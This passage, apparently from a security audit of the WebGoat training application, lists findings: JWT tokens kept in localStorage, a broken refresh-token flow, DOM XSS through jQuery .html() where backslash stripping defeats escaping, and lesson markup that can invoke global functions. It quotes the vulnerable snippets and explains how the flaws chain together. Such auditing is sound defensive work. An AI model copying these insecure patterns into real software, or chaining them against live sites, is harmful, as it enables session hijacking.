localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Access and refresh tokens are persisted in `localStorage`, which is accessible to any JavaScript running in the origin. Any XSS vulnerability allows an attacker to exfiltrate both tokens and hijack the session, including refreshing tokens after expiry.

### [LOW] Refresh token flow uses undefined variables / broken token rotation
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:38-39`
- **CWE**: CWE-457
- **Evidence**:
```
localStorage.setItem('access_token', apiToken);
localStorage.setItem('refresh_token', refreshToken);
```
- **Explanation**: `apiToken` and `refreshToken` are never defined; the success handler will throw a ReferenceError, so rotated tokens from the server are never stored. This leaves stale tokens in use and indicates the token-rotation security control is non-functional (tokens are not actually rotated client-side).

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-based XSS via `.html()` rendering of server-controlled feedback/output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-182`
- **CWE**: CWE-79
- **Evidence**:
```js
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    ...
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
```
- **Explanation**: The AJAX responses from lesson endpoints (`data.feedback`, `data.output`) are inserted into the DOM with `.html()` without sanitization. In WebGoat many lessons echo user-supplied input back in `output`/`feedback` (e.g., reflected values, SQLi/XXE lesson output), so an attacker who can influence that output (their own input, or another user's stored content in shared lessons) achieves stored/reflected JavaScript execution in the victim's session. Additionally, `removeSlashesFromJSON` (line 164-169) strips backslash escapes (`\\x` → `x`), defeating any server-side escaping of quotes/brackets (e.g. `\u003c` or `\"` sequences are unescaped before insertion), making it trivial to bypass encoding protections and inject `<script>`/`<img onerror>` payloads.

### [MEDIUM] Arbitrary callback/header function names resolved from DOM attributes into global namespace
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:86-95`
- **CWE**: CWE-79
- **Evidence**:
```js
var prepareDataFunctionName = $(curForm).attr('prepareData');
...
var submitData = (typeof webgoat.customjs[prepareDataFunctionName] === 'function') ? webgoat.customjs[prepareDataFunctionName]() : $(curForm).serialize();
...
headers: additionalHeaders,
```
- **Explanation**: Function names are taken from attacker-controllable HTML attributes of the rendered lesson content and executed from the global `webgoat.customjs` object. Since lesson content can be injected via the XSS above, an attacker controlling markup can invoke any function in `webgoat.customjs` (including supplying arbitrary `additionalHeaders`, e.g., to add cookies/authorization headers to cross-context requests) and control the data submitted to endpoints, chaining the XSS into request forgery within the application session.
